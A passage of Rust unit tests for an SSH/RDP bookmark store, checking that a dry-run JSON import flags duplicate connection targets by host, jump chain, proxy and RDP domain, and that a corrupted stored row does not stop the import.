    let s = Store::open_in_memory().unwrap();
    // A private address reached through bastion A, and an RDP host in domain CORP.
    let mut b = Bookmark::ssh("db via A", "10.0.0.5", "deploy");
    b.id = "via-a".into();
    if let Session::Ssh(x) = &mut b.session {
        x.port = 22;
        x.jump_chain = vec![JumpHost::Inline(InlineHost {
            id: "hop-mine".into(),
            host: "bastion-a.example".into(),
            port: 22,
            username: "ops".into(),
            auth_order: vec![],
            key_path: None,
            use_agent: true,
            extra: Default::default(),
        })];
    }
    s.create_bookmark(b).unwrap();
    let mut r = Bookmark::rdp("desk", "desk.example", "alice");
    r.id = "desk-corp".into();
    if let Session::Rdp(x) = &mut r.session {
        x.domain = Some("CORP".into());
    }
    let r = s.create_bookmark(r).unwrap();
    let rdp_port = match &r.session {
        Session::Rdp(x) => x.port,
        _ => unreachable!(),
    };
    let hop = |host: &str| json!([{"kind": "inline", "id": "hop-file", "host": host, "port": 22, "username": "OPS"}]);
    let doc = doc_of(json!([
        {"id": "i-same", "title": "db same bastion", "session": {"type": "ssh", "host": "10.0.0.5", "port": 22, "username": "deploy", "jump_chain": hop("Bastion-A.example")}},
        {"id": "i-other", "title": "db other bastion", "session": {"type": "ssh", "host": "10.0.0.5", "port": 22, "username": "deploy", "jump_chain": hop("bastion-b.example")}},
        {"id": "i-direct", "title": "db direct", "session": {"type": "ssh", "host": "10.0.0.5", "port": 22, "username": "deploy"}},
        {"id": "i-proxy", "title": "db proxied", "session": {"type": "ssh", "host": "10.0.0.5", "port": 22, "username": "deploy", "jump_chain": hop("bastion-a.example"),
            "proxy": {"kind": "socks5", "host": "p.example", "port": 1080}}},
        {"id": "r-same", "title": "desk corp", "session": {"type": "rdp", "host": "desk.example", "port": rdp_port, "username": "alice", "domain": "corp"}},
        {"id": "r-other", "title": "desk lab", "session": {"type": "rdp", "host": "desk.example", "port": rdp_port, "username": "alice", "domain": "LAB"}},
    ]));
    let dry = s
        .import_json(
            &doc,
            &ImportOptions {
                dry_run: true,
                ..Default::default()
            },
        )
        .unwrap();
    let flagged: Vec<(&str, &str)> = dry
        .same_target
        .iter()
        .map(|x| (x.id.as_str(), x.existing_id.as_str()))
        .collect();
    assert_eq!(
        flagged,
        vec![("i-same", "via-a"), ("r-same", "desk-corp")],
        "{:?}",
        dry.same_target
    );
}

#[test]
fn a_stored_bookmark_that_cannot_be_read_does_not_stop_an_import() {
    let s = Store::open_in_memory().unwrap();
    seed_prod(&s);
    s.with_raw_for_tests(|c| {
        c.execute(
            "INSERT INTO bookmarks(id, kind, title, host, username, tags, sort_order, created_at, updated_at, use_count, search_text, data)
             VALUES ('bad-json', 'ssh', 'bad', 'h', 'u', '', 0, 1, 1, 0, 'bad\nh\nu\n', '{broken json')",
            [],
        )?;
        Ok(())
    })
    .unwrap();
    let dry = s
        .import_json(
            &same_place_doc(),
            &ImportOptions {
                dry_run: true,
                ..Default::default()
            },
        )
        .unwrap();
    // The readable bookmark is still matched; the broken row is left out of the check only.
    assert_eq!(dry.same_target.len(), 1, "{:?}", dry.same_target);
    assert_eq!(dry.same_target[0].existing_id, "mine");
}
